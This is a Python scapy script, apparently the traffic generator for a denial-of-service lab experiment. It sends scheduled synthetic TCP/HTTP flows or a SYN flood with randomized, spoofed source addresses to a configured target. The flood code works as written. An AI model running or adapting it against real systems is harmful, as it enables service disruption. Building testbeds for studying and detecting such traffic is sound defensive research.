from scapy.all import *
import argparse
import hashlib
import json
import random
import subprocess
import time
import math
import config
import pickle
from ipaddress import ip_network

random.seed(43)

TARGET_IP = config.TARGET_IP
TARGET_PORT = config.TARGET_PORT
INTERVAL = config.INTERVAL
TOTAL_DURATION = config.TOTAL_DURATION
ATTACK_SCALE = config.ATTACK_SCALE

FLOWS_PER_IP_RANGE = (100, 300)
START_PORT = 40_000
PAYLOAD_SIZE_RANGE = (16, 1400)
TOTAL_STEPS_RANGE = (4, 101)
FLOW_TRAFFIC_VERSION = 3
SEGMENT_SIZE_RANGES = ((1, 24), (25, 96), (97, 384), (385, 1400))
# Per-flow workload styles: small fragments, mixed sizes, and bulk data.
SEGMENT_SIZE_PROFILES = (
    (0.55, 0.30, 0.10, 0.05),
    (0.20, 0.35, 0.30, 0.15),
    (0.05, 0.15, 0.30, 0.50),
)
ACK_ONLY_PROBABILITIES = (0.0, 0.10, 0.25)
# Preserve the original flow interleaving unless clustered turns are requested.
PACKETS_PER_TURN_RANGE = (1, 1)
SEND_BATCH_SIZE = 100
SEND_INTERVAL = 0.05  # Schedule rates are packets/second, sampled every 50 ms.

parser = argparse.ArgumentParser()
parser.add_argument("--source-ip", help="Local IPv4 address to send from")
parser.add_argument("--start-time", type=float, help="Shared experiment start (Unix timestamp)")
parser.add_argument(
    "--attack-mode", choices=("flow", "syn"), default="flow",
    help="flow: existing flow traffic; syn: randomized source IP/port SYN flood",
)
parser.add_argument(
    "--flow-pattern", choices=("interleaved", "clustered"), default="interleaved",
    help="flow packet order: alternate flows or emit 8-16 consecutive packets per flow",
)
args = parser.parse_args()
source_ip = args.source_ip
if args.start_time is not None and not math.isfinite(args.start_time):
    parser.error("--start-time must be finite")
if args.attack_mode == "syn" and args.flow_pattern != "interleaved":
    parser.error("--flow-pattern clustered requires --attack-mode flow")
if args.attack_mode == "syn" and source_ip not in config.SYN_SOURCE_NETWORK_BY_IP:
    parser.error("SYN mode requires --source-ip from config.PRIVATE_IP_LIST")
if args.flow_pattern == "clustered":
    PACKETS_PER_TURN_RANGE = (8, 16)

print(
    f"Sending {args.attack_mode} traffic from {source_ip} to {TARGET_IP}:{TARGET_PORT} "
    f"flow_pattern={args.flow_pattern}",
    flush=True,
)

path = "/tmp/ip_" + str(source_ip) + "_attack_scheduler.pkl"

with open(path, "rb") as file:
    profile = pickle.load(file)["values"]

profile = [x * ATTACK_SCALE for x in profile]
if not profile or not all(math.isfinite(value) and value >= 0 for value in profile):
    parser.error("The attack schedule must contain finite, non-negative rates")
if not math.isfinite(INTERVAL) or INTERVAL <= 0:
    parser.error("config.INTERVAL must be finite and positive")
if not math.isfinite(TOTAL_DURATION) or TOTAL_DURATION < 0:
    parser.error("config.TOTAL_DURATION must be finite and non-negative")

def flow_packets():
    # IPごとに異なるパターンを、同じseedで再現できるようにする。
    rng = random.Random(f"43:{source_ip}")
    # Keep traffic-shape draws separate from the existing flow/lifetime plan.
    shape_rng = random.Random(f"43:shape:{source_ip}")
    while True:
        flows_per_ip = rng.randint(*FLOWS_PER_IP_RANGE)
        flows = []
        for _ in range(flows_per_ip):
            mode = rng.choice(("tcp", "get", "post", "chunked_http"))
            body = b"X" * rng.randint(*PAYLOAD_SIZE_RANGE)
            host = f"Host: {TARGET_IP}\r\n".encode()
            if mode in ("get", "chunked_http"):
                flow_path = rng.randrange(1000)
                payload = (f"GET /test/{flow_path} HTTP/1.1\r\n".encode()
                           + host + b"Connection: keep-alive\r\n\r\n")
            elif mode == "post":
                payload = (b"POST /test HTTP/1.1\r\n" + host
                           + f"Content-Length: {len(body)}\r\n".encode()
                           + b"Connection: keep-alive\r\n\r\n" + body)
            else:
                payload = body
            # Preserve the original lifecycle draws; use this size for HTTP chunks.
            chunk_size = rng.randint(8, 32) if mode == "chunked_http" else 1400
            total_steps = rng.randint(*TOTAL_STEPS_RANGE)
            if mode == "chunked_http":
                chunks = [body[offset:offset + chunk_size]
                          for offset in range(0, len(body), chunk_size)]
                payload = (
                    f"POST /test/{flow_path} HTTP/1.1\r\n".encode()
                    + host + b"Transfer-Encoding: chunked\r\n"
                    + b"Connection: keep-alive\r\n\r\n"
                    + b"".join(f"{len(chunk):X}\r\n".encode() + chunk + b"\r\n"
                               for chunk in chunks)
                    + b"0\r\n\r\n"
                )
            flows.append((total_steps, payload,
                          shape_rng.choice(SEGMENT_SIZE_PROFILES),
                          shape_rng.choice(ACK_ONLY_PROBABILITIES)))

        sent_bytes = [0] * flows_per_ip
        next_steps = [0] * flows_per_ip
        while any(step < flow[0] for step, flow in zip(next_steps, flows)):
            for flow_id, (total_steps, data, size_weights, ack_probability) in enumerate(flows):
                first_step = next_steps[flow_id]
                if first_step >= total_steps:
                    continue
                # Emit one configured turn per active flow before moving to the next.
                turn_size = min(shape_rng.randint(*PACKETS_PER_TURN_RANGE),
                                total_steps - first_step)
                for step in range(first_step, first_step + turn_size):
                    client_isn = (100000 + flow_id * 1009) % (2**32)
                    server_isn = (200000 + flow_id * 7919) % (2**32)
                    ack = (server_isn + 1) % (2**32)
                    seq = (client_isn + 1 + sent_bytes[flow_id]) % (2**32)
                    payload = b""

                    if step == 0:
                        flags, seq, ack = "S", client_isn, 0
                    elif step == 1:
                        flags = "A"
                    elif step == total_steps - 1:
                        flags = "FA"
                    elif step > 2 and shape_rng.random() < ack_probability:
                        flags = "A"
                    else:
                        # Vary sizes within each flow, not just between flows.
                        flags = "PA"
                        low, high = shape_rng.choices(SEGMENT_SIZE_RANGES,
                                                      weights=size_weights, k=1)[0]
                        segment_size = shape_rng.randint(low, high)
                        offset = sent_bytes[flow_id] % len(data)
                        repeats = (offset + segment_size + len(data) - 1) // len(data)
                        payload = (data * repeats)[offset:offset + segment_size]
                        sent_bytes[flow_id] += len(payload)

                    next_steps[flow_id] = step + 1
                    # These are synthetic TCP/HTTP packets, without response handling.
                    yield (
                        IP(src=source_ip, dst=TARGET_IP)
                        / TCP(
                            sport=START_PORT + flow_id,
                            dport=TARGET_PORT,
                            flags=flags,
                            seq=seq,
                            ack=ack,
                        )
                        / Raw(load=payload)
                    )


def syn_packets():
    # Keep the logical AS identifiable while randomizing each packet's source.
    network = ip_network(config.SYN_SOURCE_NETWORK_BY_IP[source_ip])
    rng = random.Random(f"43:syn:{source_ip}")
    while True:
        yield (
            IP(
                src=str(network.network_address + rng.randrange(1, network.num_addresses - 1)),
                dst=TARGET_IP,
            )
            / TCP(
                sport=rng.randint(1024, 65535),
                dport=TARGET_PORT,
                flags="S",
                seq=rng.getrandbits(32),
                ack=0,
            )
        )


def scheduled_packet_counts():
    """Build a time-indexed workload independent of the sender's execution speed."""
    fractional_packets = 0.0
    for slot in range(math.ceil(TOTAL_DURATION / SEND_INTERVAL)):
        elapsed = slot * SEND_INTERVAL
        slot_duration = min(SEND_INTERVAL, TOTAL_DURATION - elapsed)
        sample_time = elapsed + slot_duration / 2
        idx = int(sample_time // INTERVAL) % len(profile)
        next_idx = (idx + 1) % len(profile)
        progress = (sample_time % INTERVAL) / INTERVAL
        base_rate = profile[idx] * (1 - progress) + profile[next_idx] * progress

        # The same source and slot always have the same noise and burst.
        rng = random.Random(f"43:rate:{source_ip}:{slot}")
        micro_wave = 0.2 * math.sin(2 * math.pi * sample_time / 5)
        rate = base_rate * (1 + micro_wave + rng.uniform(-0.15, 0.15))
        if rng.random() < 0.1:
            rate *= rng.uniform(2, 5)

        fractional_packets += max(0.0, rate) * slot_duration
        count = int(fractional_packets)
        fractional_packets -= count
        yield elapsed, slot_duration, count


def send_scheduled(packets, start_epoch):
    schedule = list(scheduled_packet_counts())
    planned_packets = sum(count for _, _, count in schedule)
    trace_metadata = {
        "source_ip": source_ip, "target": [TARGET_IP, TARGET_PORT],
        "mode": args.attack_mode, "seed": 43, "schedule": schedule,
        "flow_config": {
            "version": FLOW_TRAFFIC_VERSION,
            "flows": FLOWS_PER_IP_RANGE, "start_port": START_PORT,
            "payload_sizes": PAYLOAD_SIZE_RANGE, "steps": TOTAL_STEPS_RANGE,
            "segment_sizes": SEGMENT_SIZE_RANGES, "size_profiles": SEGMENT_SIZE_PROFILES,
            "ack_probabilities": ACK_ONLY_PROBABILITIES, "packets_per_turn": PACKETS_PER_TURN_RANGE,
        },
        "syn_network": config.SYN_SOURCE_NETWORK_BY_IP.get(source_ip),
    }
    if args.flow_pattern != "interleaved":
        trace_metadata["flow_pattern"] = args.flow_pattern
    trace_id = hashlib.sha256(json.dumps(trace_metadata, sort_keys=True).encode()).hexdigest()[:16]
    start_clock = time.monotonic() + start_epoch - time.time()
    sent_packets = expired_packets = overrun_batches = 0
    print(
        f"Traffic schedule: source={source_ip} trace_id={trace_id} seed=43 unit=packets/s "
        f"step={SEND_INTERVAL:.3f}s duration={TOTAL_DURATION:g}s "
        f"planned_packets={planned_packets} flow_pattern={args.flow_pattern}",
        flush=True,
    )
    try:
        for elapsed, slot_duration, count in schedule:
            scheduled = start_clock + elapsed
            deadline = scheduled + slot_duration
            time.sleep(max(0.0, scheduled - time.monotonic()))
            for offset in range(0, count, SEND_BATCH_SIZE):
                if time.monotonic() >= deadline:
                    # Drop expired work instead of creating a catch-up burst.
                    expired_packets += count - offset
                    break
                batch_size = min(SEND_BATCH_SIZE, count - offset)
                batch = [next(packets) for _ in range(batch_size)]
                if time.monotonic() >= deadline:
                    expired_packets += count - offset
                    break
                send(batch, verbose=False)
                sent_packets += batch_size
                if time.monotonic() > deadline:
                    overrun_batches += 1
        # Zero-rate schedules still honor the full experiment duration.
        time.sleep(max(0.0, start_clock + TOTAL_DURATION - time.monotonic()))
    finally:
        print(
            f"Traffic summary: source={source_ip} trace_id={trace_id} mode={args.attack_mode} "
            f"flow_pattern={args.flow_pattern} "
            f"planned_packets={planned_packets} sent_packets={sent_packets} "
            f"expired_packets={expired_packets} overrun_batches={overrun_batches}",
            flush=True,
        )


packets = syn_packets() if args.attack_mode == "syn" else flow_packets()
start_time = args.start_time if args.start_time is not None else time.time()
send_scheduled(packets, start_time)
